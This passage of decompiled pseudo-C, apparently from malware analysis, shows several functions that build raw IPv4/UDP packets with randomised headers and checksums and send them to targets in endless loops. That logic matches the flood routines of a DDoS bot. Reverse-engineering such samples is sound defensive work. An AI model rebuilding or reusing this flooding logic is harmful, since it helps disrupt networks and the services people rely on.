              DAT_000872bc = uVar5 ^ DAT_000872bc;
              DAT_000872c0 = uVar28 ^ DAT_000872c0;
              DAT_000872c4 = uVar24 ^ DAT_000872c4;
              DAT_000872d0 = uVar5 << 0xd | uVar30 >> 0x13;
              uVar21 = FUN_0005db08(uVar21 & ~(-1 << (uint)bVar34));
              uVar21 = uVar21 | uVar27 & uVar7;
              *(uint *)(iVar37 + iVar23 * 0x18) = uVar21;
              *(uint *)(iVar4 + 0xc) = uVar21;
            }
            puVar33 = *(undefined2 **)(iVar19 + iVar23 * 4);
            uVar7 = FUN_0005dde8();
            iVar37 = (uVar7 & 7) * 0xc;
            iVar31 = *(int *)(&DAT_000155c8 + iVar37);
            uVar24 = (uint)*(ushort *)(&DAT_000155cc + iVar37);
            uVar1 = FUN_0005db10(uVar24 + 0x28 & 0xffff);
            *(undefined *)(puVar33 + 4) = (&DAT_000155ce)[iVar37];
            puVar33[1] = uVar1;
            uVar1 = *(undefined2 *)(&DAT_000155d2 + iVar37);
            puVar33[0x10] = puVar33[0x10] & 0xff0f | (ushort)((uVar24 * 4 + 0x50 >> 4 & 0xf) << 4);
            uVar1 = FUN_0005db10(uVar1);
            puVar6 = puVar33 + 0x14;
            puVar33[0x11] = uVar1;
            FUN_00036ff0(puVar6,iVar31,uVar24);
            uVar7 = DAT_000872c0;
            uVar21 = 0;
            do {
              pcVar22 = (char *)(iVar31 + uVar21);
              uVar27 = (uint)(byte)pcVar22[1];
              if (*pcVar22 == '\b' && uVar27 == 10) {
                uVar39 = DAT_000872c4 ^ DAT_000872d4;
                uVar29 = DAT_000872cc ^ DAT_000872bc;
                uVar40 = uVar39 ^ DAT_000872bc;
                uVar5 = DAT_000872c8 ^ DAT_000872b8;
                uVar35 = DAT_000872c0 ^ DAT_000872d0;
                uVar32 = uVar5 ^ DAT_000872c0;
                uVar28 = uVar29 ^ DAT_000872c4;
                uVar36 = uVar35 ^ DAT_000872b8;
                iVar37 = DAT_000872d0 + DAT_000872b8;
                uVar27 = DAT_000872c4 << 0x11;
                uVar30 = DAT_000872c0 >> 0xf;
                DAT_000872b8 = uVar36;
                DAT_000872bc = uVar40;
                DAT_000872c0 = uVar32;
                DAT_000872c4 = uVar28;
                *(int *)((int)puVar6 + uVar21 + 2) = iVar37;
                uVar9 = uVar39 << 0xd | uVar35 >> 0x13;
                *(uint *)((int)puVar6 + uVar21 + 6) = uVar9 + uVar36;
                uVar9 = uVar32 ^ uVar9;
                uVar38 = uVar29 ^ (uVar27 | uVar30) ^ uVar40;
                uVar21 = uVar28 ^ (uVar35 << 0xd | uVar39 >> 0x13);
                uVar29 = uVar5 ^ uVar7 << 0x11 ^ uVar36;
                uVar27 = uVar38 ^ (uVar28 << 0x11 | uVar32 >> 0xf);
                uVar7 = uVar29 ^ uVar32;
                uVar30 = uVar21 << 0xd | uVar9 >> 0x13;
                uVar5 = uVar38 ^ uVar28;
                uVar28 = uVar9 ^ uVar36;
                uVar40 = uVar21 ^ uVar40;
                uVar29 = uVar29 ^ uVar32 << 0x11;
                uVar9 = uVar9 << 0xd | uVar21 >> 0x13;
                break;
              }
              uVar21 = uVar21 + uVar27 & 0xffff;
              uVar27 = DAT_000872cc;
              uVar30 = DAT_000872d0;
              uVar5 = DAT_000872c4;
              uVar28 = DAT_000872b8;
              uVar40 = DAT_000872bc;
              uVar29 = DAT_000872c8;
              uVar9 = DAT_000872d4;
            } while (uVar21 < uVar24);
            puVar33[2] = (short)uVar30 + (short)uVar28;
            uVar30 = uVar7 ^ uVar30;
            uVar9 = uVar5 ^ uVar9;
            local_38 = uVar27 ^ uVar40 ^ (uVar5 << 0x11 | uVar7 >> 0xf);
            uVar36 = uVar9 ^ uVar40;
            local_30 = uVar30 << 0xd | uVar9 >> 0x13;
            uVar9 = uVar9 << 0xd | uVar30 >> 0x13;
            uVar30 = uVar30 ^ uVar28;
            local_34 = uVar29 ^ uVar28 ^ uVar7 << 0x11;
            uVar7 = uVar29 ^ uVar28 ^ uVar7;
            uVar5 = uVar27 ^ uVar40 ^ uVar5;
            uVar21 = local_54;
            if (local_54 == 0) {
              uVar40 = local_38 ^ uVar36;
              uVar28 = uVar7 ^ uVar9;
              local_38 = uVar40 ^ (uVar5 << 0x11 | uVar7 >> 0xf);
              uVar27 = uVar5 ^ local_30;
              uVar36 = uVar27 ^ uVar36;
              local_30 = uVar28 << 0xd | uVar27 >> 0x13;
              uVar21 = local_34 ^ uVar30;
              local_34 = uVar21 ^ uVar7 << 0x11;
              uVar7 = uVar21 ^ uVar7;
              uVar5 = uVar40 ^ uVar5;
              uVar21 = uVar9 + uVar30 & 0xffff;
              uVar30 = uVar28 ^ uVar30;
              uVar9 = uVar27 << 0xd | uVar28 >> 0x13;
            }
            uVar1 = FUN_0005db10(uVar21);
            puVar33[10] = uVar1;
            uVar21 = local_58;
            if (local_58 == 0) {
              uVar28 = uVar7 ^ uVar9;
              uVar21 = local_38 ^ uVar36;
              local_38 = uVar21 ^ (uVar5 << 0x11 | uVar7 >> 0xf);
              uVar27 = uVar5 ^ local_30;
              uVar5 = uVar21 ^ uVar5;
              uVar36 = uVar27 ^ uVar36;
              local_30 = uVar28 << 0xd | uVar27 >> 0x13;
              uVar21 = local_34 ^ uVar30;
              local_34 = uVar21 ^ uVar7 << 0x11;
              uVar7 = uVar21 ^ uVar7;
              uVar21 = uVar9 + uVar30 & 0xffff;
              uVar30 = uVar28 ^ uVar30;
              uVar9 = uVar27 << 0xd | uVar28 >> 0x13;
            }
            uVar1 = FUN_0005db10(uVar21);
            *(uint *)(puVar33 + 0xc) = uVar9 + uVar30;
            puVar33[5] = 0;
            uVar9 = uVar7 ^ uVar9;
            uVar28 = uVar9 ^ uVar30;
            uVar27 = local_34 ^ uVar30 ^ uVar7 << 0x11 ^ uVar28;
            uVar21 = local_34 ^ uVar30 ^ uVar7;
            DAT_000872c0 = uVar27 ^ uVar21;
            DAT_000872c8 = uVar27 ^ uVar21 << 0x11;
            local_30 = uVar5 ^ local_30;
            uVar27 = local_38 ^ uVar36 ^ (uVar5 << 0x11 | uVar7 >> 0xf) ^ local_30 ^ uVar36;
            uVar5 = local_38 ^ uVar36 ^ uVar5;
            DAT_000872c4 = uVar27 ^ uVar5;
            uVar7 = local_30 << 0xd | uVar9 >> 0x13;
            *(uint *)(puVar33 + 0xe) = uVar7 + uVar28;
            uVar7 = uVar21 ^ uVar7;
            DAT_000872cc = uVar27 ^ (uVar5 << 0x11 | uVar21 >> 0xf);
            uVar5 = uVar5 ^ (uVar9 << 0xd | local_30 >> 0x13);
            DAT_000872b8 = uVar7 ^ uVar28;
            DAT_000872bc = uVar5 ^ local_30 ^ uVar36;
            DAT_000872d4 = uVar7 << 0xd | uVar5 >> 0x13;
            DAT_000872d0 = uVar5 << 0xd | uVar7 >> 0x13;
            puVar33[0xb] = uVar1;
            iVar37 = FUN_0005dbe8(*puVar33);
            iVar31 = FUN_0005dbe8(puVar33[1]);
            iVar10 = FUN_0005dbe8(puVar33[2]);
            iVar11 = FUN_0005dbe8(puVar33[3]);
            iVar12 = FUN_0005dbe8(puVar33[4]);
            iVar13 = FUN_0005dbe8(puVar33[5]);
            iVar14 = FUN_0005dbe8(puVar33[6]);
            iVar15 = FUN_0005dbe8(puVar33[7]);
            iVar16 = FUN_0005dbe8(puVar33[8]);
            iVar17 = FUN_0005dbe8(puVar33[9]);
            uVar7 = iVar37 + iVar31 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 +
                    iVar17;
            if (0xffff < uVar7) {
              do {
                uVar7 = (uVar7 >> 0x10) + (uVar7 & 0xffff);
              } while (uVar7 >> 0x10 != 0);
            }
            uVar27 = *(uint *)(puVar33 + 6);
            puVar33[5] = ~(ushort)uVar7;
            uVar30 = (uVar24 + 0x12 >> 1) + 1;
            uVar5 = uVar30 & 0xfffffffc;
            auVar42 = ZEXT816(0);
            uVar21 = *(uint *)(puVar33 + 8);
            iVar37 = uVar24 + 0x14 + uVar5 * -2;
            puVar33[0x12] = 0;
            uVar7 = 0;
            do {
              uVar28 = uVar7 + 8;
              auVar42 = VectorAdd(auVar42,*(undefined8 *)((int)puVar33 + uVar7 + 0x14),2,1);
              uVar7 = uVar28;
            } while ((uVar30 * 2 & 0xfffffff9) != uVar28);
            uVar41 = VectorAdd(auVar42._0_8_,auVar42._8_8_,4);
            iVar10 = (int)uVar41 + (int)((ulonglong)uVar41 >> 0x20);
            puVar26 = puVar33 + 10 + uVar5;
            iVar31 = FUN_0005db10(uVar24 + 0x14 & 0xffff);
            if (uVar30 != uVar5) {
              uVar7 = uVar24 + uVar5 * -2 + 0x16;
              puVar25 = puVar26;
              do {
                uVar30 = uVar7;
                puVar26 = puVar25 + 1;
                uVar7 = uVar30 - 2;
                iVar10 = iVar10 + (uint)*puVar25;
                puVar25 = puVar26;
              } while (3 < uVar7);
              iVar37 = uVar30 - 4;
            }
            if (iVar37 == 1) {
              iVar10 = iVar10 + (uint)(byte)*puVar26;
            }
            iVar37 = FUN_0005db10(*(undefined1 *)((int)puVar33 + 9));
            uVar7 = iVar31 + (uVar27 >> 0x10) + (uVar27 & 0xffff) + (uVar21 >> 0x10) +
                    (uVar21 & 0xffff) + iVar10 + iVar37;
            if (0xffff < uVar7) {
              do {
                uVar7 = (uVar7 >> 0x10) + (uVar7 & 0xffff);
              } while (uVar7 >> 0x10 != 0);
            }
            puVar33[0x12] = ~(ushort)uVar7;
            *(undefined2 *)(iVar4 + 10) = uVar1;
            FUN_0005dc84(iVar3,puVar33,uVar24 + 0x28,0x4000,iVar4 + 8,0x10);
            iVar4 = *(int *)(param_1 + 0xc);
            iVar23 = iVar23 + 1;
          } while (iVar23 < iVar4);
        }
        if (iVar18 != 0) {
          FUN_00063a98();
          iVar4 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00063784(iVar3);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_000423f0 @ 000423f0
// ---------------------------------------------------------

void FUN_000423f0(int param_1)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  ushort uVar3;
  undefined2 uVar4;
  undefined4 *puVar5;
  int iVar6;
  undefined2 *puVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  ushort *puVar19;
  byte bVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  uint uVar24;
  uint uVar25;
  char *pcVar26;
  int extraout_r2;
  uint uVar27;
  uint uVar28;
  uint *puVar29;
  uint uVar30;
  uint uVar31;
  char *pcVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  uint uVar36;
  uint uVar37;
  uint uVar38;
  uint uVar39;
  uint uVar40;
  int iVar41;
  uint uVar42;
  ushort *puVar43;
  undefined4 *puVar44;
  uint uVar45;
  int iVar46;
  uint uVar47;
  uint uVar48;
  bool bVar49;
  undefined1 auVar50 [16];
  undefined8 uVar51;
  int local_94;
  uint local_78;
  uint local_74;
  uint local_6c;
  uint local_50;
  uint local_4c;
  uint local_40;
  uint local_3c;
  uint local_34;
  uint local_2c;
  undefined4 local_28;
  
  pcVar32 = *(char **)(param_1 + 0x18);
  if (pcVar32 == (char *)0x0) {
    iVar21 = 0;
    local_6c = 0;
    local_50 = 0;
    local_78 = 0;
    local_74 = 0;
  }
  else {
    iVar21 = 0;
    local_78 = 0;
    local_74 = 0;
    pcVar26 = pcVar32;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar26 == '\0') {
          if (*(undefined2 **)(pcVar32 + iVar21 * 0xc + 4) != (undefined2 *)0x0) {
            local_74 = FUN_0005dbe8(**(undefined2 **)(pcVar32 + iVar21 * 0xc + 4));
            goto LAB_0004248c;
          }
          break;
        }
        iVar21 = iVar21 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar21);
      local_74 = 0;
    }
LAB_0004248c:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar21 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x01') {
          if (*(undefined2 **)(pcVar32 + iVar21 * 0xc + 4) != (undefined2 *)0x0) {
            local_78 = FUN_0005dbe8(**(undefined2 **)(pcVar32 + iVar21 * 0xc + 4));
            goto LAB_000424e4;
          }
          break;
        }
        iVar21 = iVar21 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar21);
      local_78 = 0;
    }
LAB_000424e4:
    iVar22 = 0;
    iVar21 = 0;
    pcVar26 = pcVar32;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0004253c:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      do {
        if (*pcVar26 == '\t') {
          if (*(undefined4 **)(pcVar32 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            iVar21 = FUN_0005dbe0(**(undefined4 **)(pcVar32 + iVar22 * 0xc + 4));
            goto LAB_0004253c;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      iVar21 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x06') {
          local_6c = *(uint *)(pcVar32 + iVar23 * 0xc + 4);
          local_50 = *(uint *)(pcVar32 + iVar23 * 0xc + 8);
          goto joined_r0x000425c4;
        }
        iVar23 = iVar23 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (iVar22 != iVar23);
    }
    local_50 = 0;
    local_6c = 0;
joined_r0x000425c4:
    if (((param_1 != 0) && (pcVar32 != (char *)0x0)) && (0 < *(int *)(param_1 + 0x10))) {
      iVar22 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x0e') {
          iVar23 = *(int *)(pcVar32 + iVar22 * 0xc + 4);
          if ((iVar23 != 0) && (uVar45 = *(uint *)(pcVar32 + iVar22 * 0xc + 8), 1 < uVar45)) {
            puVar5 = (undefined4 *)thunk_FUN_0005c234(uVar45);
            if (puVar5 == (undefined4 *)0x0) {
              uVar34 = 0;
              puVar44 = (undefined4 *)0x0;
              goto LAB_00042678;
            }
            FUN_00036ff0(puVar5,iVar23,uVar45);
            if (3 < uVar45) {
              uVar34 = FUN_0005dbe0(*puVar5);
              puVar44 = (undefined4 *)FUN_0005b388(uVar34,4);
              puVar1 = puVar5;
              uVar38 = uVar34;
              puVar2 = puVar44;
              if (puVar44 != (undefined4 *)0x0) goto joined_r0x00043068;
              goto LAB_000430d4;
            }
            uVar34 = 0;
            puVar44 = (undefined4 *)FUN_0005b388(0,4);
            goto LAB_000430d8;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
  }
  uVar34 = 0;
  puVar44 = (undefined4 *)0x0;
LAB_00042678:
  pcVar32 = *(char **)(param_1 + 0x18);
  uVar45 = 0;
  if (pcVar32 != (char *)0x0) {
    uVar38 = 0;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_000426e4:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar22 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\a') {
          if (*(undefined4 **)(pcVar32 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            uVar38 = FUN_0005dbe0(**(undefined4 **)(pcVar32 + iVar22 * 0xc + 4));
            goto LAB_000426e4;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      uVar38 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    uVar45 = 0;
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\b') {
          uVar45 = 0;
          if (((*(undefined4 **)(pcVar32 + iVar23 * 0xc + 4) != (undefined4 *)0x0) &&
              (uVar24 = FUN_0005dbe0(**(undefined4 **)(pcVar32 + iVar23 * 0xc + 4)), uVar38 < uVar24
              )) && ((uVar38 != 0 && (uVar24 = uVar24 + 1, uVar45 = uVar38, uVar38 < uVar24)))) {
            uVar27 = DAT_000872c8 ^ DAT_000872b8;
            uVar37 = DAT_000872cc ^ DAT_000872bc;
            DAT_000872c8 = uVar27 ^ DAT_000872c0 << 0x11;
            uVar35 = DAT_000872c0 ^ DAT_000872d0;
            uVar45 = DAT_000872c4 ^ DAT_000872d4;
            DAT_000872cc = uVar37 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            bVar49 = CARRY4(DAT_000872d0,DAT_000872b8);
            iVar23 = DAT_000872d0 + DAT_000872b8;
            iVar22 = DAT_000872d4 + DAT_000872bc;
            DAT_000872b8 = uVar35 ^ DAT_000872b8;
            DAT_000872bc = uVar45 ^ DAT_000872bc;
            DAT_000872c0 = uVar27 ^ DAT_000872c0;
            DAT_000872c4 = uVar37 ^ DAT_000872c4;
            DAT_000872d0 = uVar45 << 0xd | uVar35 >> 0x13;
            DAT_000872d4 = uVar35 << 0xd | uVar45 >> 0x13;
            FUN_00037550(iVar23,iVar22 + (uint)bVar49,(uVar24 - uVar38) + 1,
                         (uint)(0xfffffffe < uVar24 - uVar38) - (uint)(uVar24 < uVar38));
            uVar45 = uVar38 + extraout_r2;
          }
          goto LAB_00042844;
        }
        iVar23 = iVar23 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (iVar22 != iVar23);
      uVar45 = 0;
    }
  }
LAB_00042844:
  uVar38 = local_50;
  if (local_50 != 0) {
    uVar38 = local_6c;
  }
  if ((((local_50 != 0 && uVar38 != 0) && (uVar34 != 0 && puVar44 != (undefined4 *)0x0)) &&
      (iVar22 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4), iVar22 != 0)) &&
     (iVar23 = FUN_0005ddb4(2,3,0x11), iVar23 != -1)) {
    local_28 = 1;
    iVar6 = FUN_0005dcb4(iVar23,0,3,&local_28,4);
    if (iVar6 != -1) {
      iVar6 = *(int *)(param_1 + 0xc);
      if (0 < iVar6) {
        iVar41 = 0;
        uVar38 = 0;
        do {
          iVar46 = *(int *)(param_1 + 0x14);
          puVar7 = (undefined2 *)FUN_0005b388(0x5e6,1);
          *(undefined2 **)(iVar22 + uVar38 * 4) = puVar7;
          FUN_00061b28(puVar7 + 1,0,0x5e4);
          iVar6 = uVar38 - (uVar38 / uVar34) * uVar34;
          puVar7[4] = 0x1140;
          *puVar7 = 0x45;
          uVar38 = uVar38 + 1;
          *(undefined4 *)(puVar7 + 8) = puVar44[iVar6];
          uVar24 = DAT_000872c0;
          puVar7[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
          uVar37 = DAT_000872c0 ^ DAT_000872d0;
          uVar35 = DAT_000872c4 ^ DAT_000872d4;
          uVar27 = DAT_000872c8 ^ DAT_000872b8;
          DAT_000872c8 = uVar27 ^ DAT_000872c0 << 0x11;
          uVar47 = DAT_000872cc ^ DAT_000872bc;
          DAT_000872b8 = uVar37 ^ DAT_000872b8;
          DAT_000872bc = uVar35 ^ DAT_000872bc;
          DAT_000872c0 = uVar27 ^ DAT_000872c0;
          *(undefined4 *)(puVar7 + 6) = *(undefined4 *)(iVar46 + iVar41);
          uVar27 = uVar47 ^ DAT_000872c4;
          DAT_000872d0 = uVar35 << 0xd | uVar37 >> 0x13;
          DAT_000872cc = uVar47 ^ (DAT_000872c4 << 0x11 | uVar24 >> 0xf);
          DAT_000872d4 = uVar37 << 0xd | uVar35 >> 0x13;
          iVar41 = iVar41 + 0x18;
          iVar6 = *(int *)(param_1 + 0xc);
          DAT_000872c4 = uVar27;
        } while ((int)uVar38 < iVar6);
      }
      uVar35 = local_50 + 8;
      uVar38 = (local_50 + 6 >> 1) + 1;
      uVar24 = uVar38 & 0xfffffffc;
      uVar27 = uVar35 + uVar24 * -2;
      local_94 = 0;
      do {
        if (0 < iVar6) {
          uVar8 = FUN_0005db10(local_50 + 0x1c & 0xffff);
          iVar6 = FUN_0005db10(uVar35 & 0xffff);
          uVar9 = FUN_0005dbe8(uVar8);
          uVar37 = 0;
          do {
            uVar30 = DAT_000872d0;
            uVar25 = DAT_000872c8;
            uVar10 = DAT_000872c4;
            uVar36 = DAT_000872c0;
            uVar28 = DAT_000872bc;
            uVar47 = DAT_000872b8;
            puVar7 = *(undefined2 **)(iVar22 + uVar37 * 4);
            puVar29 = (uint *)(*(int *)(param_1 + 0x14) + uVar37 * 0x18);
            local_34 = DAT_000872c8;
            local_2c = DAT_000872cc;
            if ((char)puVar29[1] == ' ') {
              local_3c = DAT_000872d0;
              local_4c = DAT_000872b8;
              local_40 = DAT_000872d4;
              uVar39 = DAT_000872c4;
              uVar42 = DAT_000872bc;
            }
            else {
              uVar42 = DAT_000872c4 ^ DAT_000872d4;
              uVar39 = DAT_000872cc ^ DAT_000872bc;
              local_4c = DAT_000872c0 ^ DAT_000872d0;
              local_2c = uVar39 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
              local_3c = uVar42 << 0xd | local_4c >> 0x13;
              local_40 = local_4c << 0xd | uVar42 >> 0x13;
              bVar20 = 0x20 - (char)puVar29[1];
              uVar40 = FUN_0005db08(-1 << (uint)bVar20);
              local_4c = local_4c ^ uVar47;
              uVar42 = uVar42 ^ uVar28;
              local_34 = uVar25 ^ uVar47 ^ uVar36 << 0x11;
              uVar36 = uVar25 ^ uVar47 ^ uVar36;
              uVar39 = uVar39 ^ uVar10;
              uVar28 = puVar29[3];
              DAT_000872b8 = local_4c;
              DAT_000872bc = uVar42;
              DAT_000872c0 = uVar36;
              DAT_000872c4 = uVar39;
              DAT_000872c8 = local_34;
              DAT_000872cc = local_2c;
              DAT_000872d0 = local_3c;
              DAT_000872d4 = local_40;
              uVar47 = FUN_0005db08(uVar30 + uVar47 & ~(-1 << (uint)bVar20));
              uVar47 = uVar47 | uVar28 & uVar40;
              puVar29[3] = uVar47;
              *puVar29 = uVar47;
            }
            puVar43 = puVar7 + 10;
            puVar7[2] = (short)local_3c + (short)local_4c;
            uVar10 = puVar44[uVar37 - (uVar37 / uVar34) * uVar34];
            *(uint *)(puVar7 + 8) = uVar10;
            uVar25 = *puVar29;
            uVar30 = uVar36 ^ local_3c;
            *(uint *)(puVar7 + 6) = uVar25;
            puVar7[1] = (short)uVar8;
            uVar33 = local_2c ^ uVar42 ^ (uVar39 << 0x11 | uVar36 >> 0xf);
            local_40 = uVar39 ^ local_40;
            uVar40 = uVar30 << 0xd | local_40 >> 0x13;
            uVar39 = local_2c ^ uVar42 ^ uVar39;
            local_3c = local_40 << 0xd | uVar30 >> 0x13;
            local_40 = local_40 ^ uVar42;
            uVar28 = local_34 ^ local_4c ^ uVar36;
            local_2c = local_34 ^ local_4c ^ uVar36 << 0x11;
            uVar30 = uVar30 ^ local_4c;
            uVar47 = local_78;
            local_34 = uVar33;
            if (local_78 == 0) {
              uVar31 = uVar39 ^ uVar40;
              uVar48 = uVar28 ^ local_3c;
              uVar47 = local_3c + uVar30;
              local_3c = uVar31 << 0xd | uVar48 >> 0x13;
              uVar40 = uVar48 << 0xd | uVar31 >> 0x13;
              uVar36 = uVar39 << 0x11;
              uVar42 = uVar28 >> 0xf;
              uVar33 = uVar33 ^ local_40;
              local_40 = uVar31 ^ local_40;
              uVar39 = uVar33 ^ uVar39;
              uVar31 = local_2c ^ uVar30;
              uVar30 = uVar48 ^ uVar30;
              local_2c = uVar31 ^ uVar28 << 0x11;
              uVar47 = uVar47 & 0xffff;
              uVar28 = uVar31 ^ uVar28;
              local_34 = uVar33 ^ (uVar36 | uVar42);
            }
            DAT_000872b8 = uVar30;
            DAT_000872bc = local_40;
            DAT_000872c0 = uVar28;
            DAT_000872c4 = uVar39;
            DAT_000872c8 = local_2c;
            DAT_000872cc = local_34;
            DAT_000872d0 = local_3c;
            DAT_000872d4 = uVar40;
            uVar3 = FUN_0005db10(uVar47);
            *puVar43 = uVar3;
            uVar47 = local_74;
            if (local_74 == 0) {
              uVar47 = uVar28 ^ local_3c;
              DAT_000872c8 = local_2c ^ uVar30 ^ uVar28 << 0x11;
              DAT_000872c0 = local_2c ^ uVar30 ^ uVar28;
              uVar40 = uVar39 ^ uVar40;
              DAT_000872cc = local_34 ^ local_40 ^ (uVar39 << 0x11 | uVar28 >> 0xf);
              DAT_000872c4 = local_34 ^ local_40 ^ uVar39;
              DAT_000872b8 = uVar47 ^ uVar30;
              DAT_000872bc = uVar40 ^ local_40;
              DAT_000872d4 = uVar47 << 0xd | uVar40 >> 0x13;
              DAT_000872d0 = uVar40 << 0xd | uVar47 >> 0x13;
              uVar47 = local_3c + uVar30 & 0xffff;
            }
            uVar4 = FUN_0005db10(uVar47);
            puVar7[0xb] = uVar4;
            puVar7[0xc] = (short)iVar6;
            FUN_00036ff0(puVar7 + 0xe,local_6c,local_50);
            puVar7[5] = 0;
            iVar41 = FUN_0005dbe8(*puVar7);
            iVar46 = FUN_0005dbe8(puVar7[1]);
            iVar11 = FUN_0005dbe8(puVar7[2]);
            iVar12 = FUN_0005dbe8(puVar7[3]);
            iVar13 = FUN_0005dbe8(puVar7[4]);
            iVar14 = FUN_0005dbe8(puVar7[5]);
            iVar15 = FUN_0005dbe8(puVar7[6]);
            iVar16 = FUN_0005dbe8(puVar7[7]);
            iVar17 = FUN_0005dbe8(puVar7[8]);
            iVar18 = FUN_0005dbe8(puVar7[9]);
            uVar47 = iVar41 + iVar46 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17
                     + iVar18;
            if (0xffff < uVar47) {
              do {
                uVar47 = (uVar47 >> 0x10) + (uVar47 & 0xffff);
              } while (uVar47 >> 0x10 != 0);
            }
            iVar41 = 0;
            uVar47 = ~uVar47;
            puVar7[0xd] = 0;
            puVar7[5] = (short)uVar47;
            uVar28 = uVar35;
            if (1 < (int)uVar35) {
              puVar19 = puVar43;
              if (local_50 < 0xfffffffa) {
                auVar50 = ZEXT816(0);
                uVar47 = uVar24;
                do {
                  uVar51 = *(undefined8 *)puVar19;
                  puVar19 = puVar19 + 4;
                  uVar47 = uVar47 - 4;
                  auVar50 = VectorAdd(auVar50,uVar51,2,1);
                } while (uVar47 != 0);
                uVar51 = VectorAdd(auVar50._0_8_,auVar50._8_8_,4);
                iVar41 = (int)uVar51 + (int)((ulonglong)uVar51 >> 0x20);
                puVar43 = puVar43 + uVar24;
                uVar47 = uVar27;
                uVar28 = uVar27;
                puVar19 = puVar43;
                if (uVar38 == uVar24) goto LAB_00042fac;
              }
              do {
                puVar43 = puVar19 + 1;
                iVar41 = iVar41 + (uint)*puVar19;
                uVar47 = uVar28 - 2;
                bVar49 = 3 < uVar28;
                uVar28 = uVar47;
                puVar19 = puVar43;
              } while (bVar49);
            }
LAB_00042fac:
            if (uVar28 == 1) {
              uVar47 = (uint)(byte)*puVar43;
            }
            if (uVar28 == 1) {
              iVar41 = iVar41 + uVar47;
            }
            iVar46 = FUN_0005db10(*(undefined1 *)((int)puVar7 + 9));
            uVar47 = iVar6 + (uVar25 >> 0x10) + (uVar25 & 0xffff) + (uVar10 >> 0x10) +
                     (uVar10 & 0xffff) + iVar41 + iVar46;
            if (0xffff < uVar47) {
              do {
                uVar47 = (uVar47 >> 0x10) + (uVar47 & 0xffff);
              } while (uVar47 >> 0x10 != 0);
            }
            puVar7[0xd] = ~(ushort)uVar47;
            FUN_0005dc84(iVar23,puVar7,uVar9,0,puVar29 + 2,0x10);
            uVar37 = uVar37 + 1;
          } while ((int)uVar37 < *(int *)(param_1 + 0xc));
        }
        if ((uVar45 != 0) && (local_94 = local_94 + 1, (int)uVar45 <= local_94)) {
          FUN_00063a4c(1);
          local_94 = 0;
        }
        if (iVar21 != 0) {
          FUN_00063a98(iVar21);
        }
        iVar6 = *(int *)(param_1 + 0xc);
      } while( true );
    }
    FUN_00063784(iVar23);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
joined_r0x00043068:
  if (uVar38 != 0) {
    uVar45 = uVar45 - 4;
    if (3 < uVar45) goto code_r0x00043084;
    thunk_FUN_0005b784(puVar44);
LAB_000430d4:
    puVar44 = (undefined4 *)0x0;
  }
  goto LAB_000430d8;
code_r0x00043084:
  uVar8 = FUN_0005dbe0(puVar1[1]);
  *puVar2 = uVar8;
  puVar1 = puVar1 + 1;
  uVar38 = uVar38 - 1;
  puVar2 = puVar2 + 1;
  goto joined_r0x00043068;
LAB_000430d8:
  thunk_FUN_0005b784(puVar5);
  goto LAB_00042678;
}


// ---------------------------------------------------------
// Function: FUN_000430fc @ 000430fc
// ---------------------------------------------------------

void FUN_000430fc(int param_1)

{
  bool bVar1;
  char cVar2;
  undefined2 uVar3;
  short sVar4;
  int iVar5;
  byte bVar6;
  char *pcVar7;
  uint uVar8;
  int extraout_r2;
  uint uVar9;
  char *pcVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  uint uVar18;
  uint uVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  bool bVar23;
  uint local_84;
  uint local_7c;
  uint local_78;
  uint local_74;
  int local_6c;
  uint local_58;
  undefined8 local_48;
  undefined8 uStack_40;
  uint local_34;
  int local_30;
  int local_2c;
  
  pcVar10 = *(char **)(param_1 + 0x18);
  iVar17 = 0;
  local_34 = 0;
  local_48 = 0;
  uStack_40 = 0;
